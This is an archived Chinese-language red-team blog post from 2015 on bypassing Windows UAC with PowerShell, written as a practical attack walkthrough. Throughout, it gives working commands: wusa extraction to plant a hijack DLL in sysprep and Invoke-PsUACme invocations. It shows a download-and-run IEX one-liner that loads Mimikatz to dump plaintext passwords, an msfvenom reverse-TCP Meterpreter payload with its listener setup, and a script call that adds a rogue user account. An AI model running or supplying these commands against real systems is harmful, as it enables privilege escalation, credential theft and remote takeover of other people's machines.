---
title: 使用Powershell Bypass UAC
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Powershell_Bypass_UAC.html
published_at: '2015-10-30'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Powershell
- uac
summary: 0x00 简介UAC(User Account Control，用户帐户控制)是微软为提高系统安全而在Windows Vista中引入的新技术，它要求用户在执行可能会影响计算机运行的操作或执行更改影响其他用户的设置的操作之前，提供权限或管理员‌密码。也就是说一旦用户允许启动的应用程序通过UAC验证，那么这个程序也就有了...
license: 版权归原作者所有
content_hash: sha256:d34d265d2235ece29bc0113d86cdd2de38d34ec9237ec940bec77267434b3951
---

> **原文标题**：使用Powershell Bypass UAC
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Powershell_Bypass_UAC.html>
> **发布日期**：2015-10-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 简介

UAC(User Account Control，用户帐户控制)是微软为提高系统安全而在Windows Vista中引入的新技术，它要求用户在执行可能会影响计算机运行的操作或执行更改影响其他用户的设置的操作之前，提供权限或管理员‌密码。也就是说一旦用户允许启动的应用程序通过UAC验证，那么这个程序也就有了管理员权限。许多情况下，我们获取了反弹的shell但是由于UAC这个烦人的东西并不能获取最高的权限，今天主要介绍使用powershell来bypass uac从而获取更高的权限。

## 0x01 Bypass UAC

通常绕过UAC的方法如下：

- step1: 复制DLL文件到C:\Windows\System32\sysprep目录，DLL的名字取决于操作系统版本，比如Windows7为CRYPTBASE.dll，Windows8为shcore.dll。
- step2：从上面的目录执行Sysprep.exe。他将加载上面的DLL，完成权限的提升。

具体dll名及利用exe如下表：

![EDDA46A0-E2D7-47B7-9018-857B0D60CCDC.png](./images/01.webp)

总结了一下突破Windows UAC的方式主要有以下几种：

- 1、使用IFileOperation COM接口；
- 2、使用Wusa.exe的extract选项；
- 3、远程注入SHELLCODE 到傀儡进程;
- 4、DLL劫持，劫持系统的DLL文件；
- 5、直接提权过UAC;
- 6、MS15-076(感觉上也可以用到) [POC](https://github.com/monoxgas/Trebuchet)。

部分方式需要我们将DLL文件拷贝到相应的目录，这里拿Sysprep来做测试，要往这个目录拷贝文件需要管理员的权限，直接copy是不可以的,本文介绍的脚本使用了第二种方式，下面是一个测试。
使用copy:

```taggerscript
C:\UAC>copy evil.dll C:\Windows\System32\sysprep\
```

![1444279395999.png](./images/02.webp)

使用Wusa.exe：

```taggerscript
C:\> makecab C:\uac\evil.dll C:\uac\uac.cab
C:\> wusa C:\uac\uac.cab /extract:C:\Windows\System32\sysprep\
```

![1444279504342.png](./images/03.webp)

可以看到使用wusa成功拷贝。

## 0x02 Invoke-PsUACme

[Invoke-PsUACme](https://raw.githubusercontent.com/samratashok/nishang/master/Escalation/Invoke-PsUACme.ps1) 是nishang的一个脚本，该脚本使用了列表中的几个方式来进行bypass UAC，目前支持Win7 ，Win8,由于Win10的wusa extract选项不在受支持，所以此脚本并不适用于Win10。
该脚本的所使用的DLL来自于开源项目[UACME](https://github.com/hfiref0x/UACME)。nishang作者对代码进行了一下简单地修改，这里就不详细说了。
这里介绍一下脚本的使用,加载脚本：

```livescript
PS C:\UAC> . .\Invoke-PsUACme.ps1
```

查看说明：

```bash
PS C:\UAC> help Invoke-PsUACme
```

> 主要参数说明：**Payload**为自定义要执行的程序；**method**为bypass的方式，包括Sysprep，OOBE，ActionQueue等几种；**Verbose**显示程序运行过程；**CustomDLL64,CustomDLL32**可以指定自定义DLL。

执行：

```mathematica
PS C:\UAC> Invoke-PsUACme -Verbose
```

![1444280708707.png](./images/04.webp)

使用Sysprep执行payload:

```oxygene
PS C:\UAC> Invoke-PsUACme -method sysprep -Payload "cmd.exe"
```

![1444280844406.png](./images/05.webp)

`执行某个自定义程序需要在payload出填写绝对路径`。

自定义DLL：

```taggerscript
PS C:\> Invoke-PSUACMe -CustomDll64 C:\test\test64.dll -CustomDll32 C:\test\test32.dll -Verbose"
```

## 0x03 能做什么

1）通过bypass UAC我们可以通过普通的cmd抓到管理员密码。
普通cmd运行在线抓明文：

```less
powershell IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1'); Invoke-Mimikatz
```

![1444282116870.png](./images/06.webp)

bypass UAC以后：

```livescript
PS C:\UAC> . .\Invoke-PsUACme.ps1
PS C:\UAC> Invoke-PsUACme -Payload "powershell -noexit IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1'); Invoke-Mimikatz"
```

![1444282332596.png](./images/07.webp)

2) 让meterpreter获得更高的权限。
生成payload:

```stylus
☁  ~  sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=x.x.x.x LPORT=8889 -f psh-reflection
```

将输出文件保存为psh.ps1

msf开启监听：

```gams
msf > use exploit/multi/handler
msf exploit(handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf exploit(handler) > set lhost x.x.x.x
lhost => x.x.x.x
msf exploit(handler) > set lport 8889
lport => 8889
msf exploit(handler) > exploit
```

普通cmd执行:

![1444283744791.png](./images/08.webp)

bypass UAC 以后执行：

![1444284083158.png](./images/09.webp)

## 0x04 Win10 Bypass UAC

我修改了一个使用远程注入方式Bypass UAC的powersell脚本以支持Win10,脚本地址：[戳我](https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/invoke-BypassUAC.ps1)

使用方式与nishang不同，并没有回显，使用win10进行测试：

```smali
PS F:\drops\UAC> . .\invoke-BypassUAC.ps1
PS F:\drops\UAC> invoke-BypassUAC -Command 'net user 1 "Password123!" /add'
```

![1444287918484.png](./images/10.webp)

除了上面的脚本，[UACME](https://github.com/hfiref0x/UACME)也很好的支持win10,使用方式为：

```llvm
akagi32.exe 1
akagi64.exe 3
akagi32 1 c:\windows\system32\calc.exe
akagi64 3 c:\windows\system32\cmd.exe
```

## 0x05 小结

绕过UAC能获取更高的权限，你还发愁抓密码么？
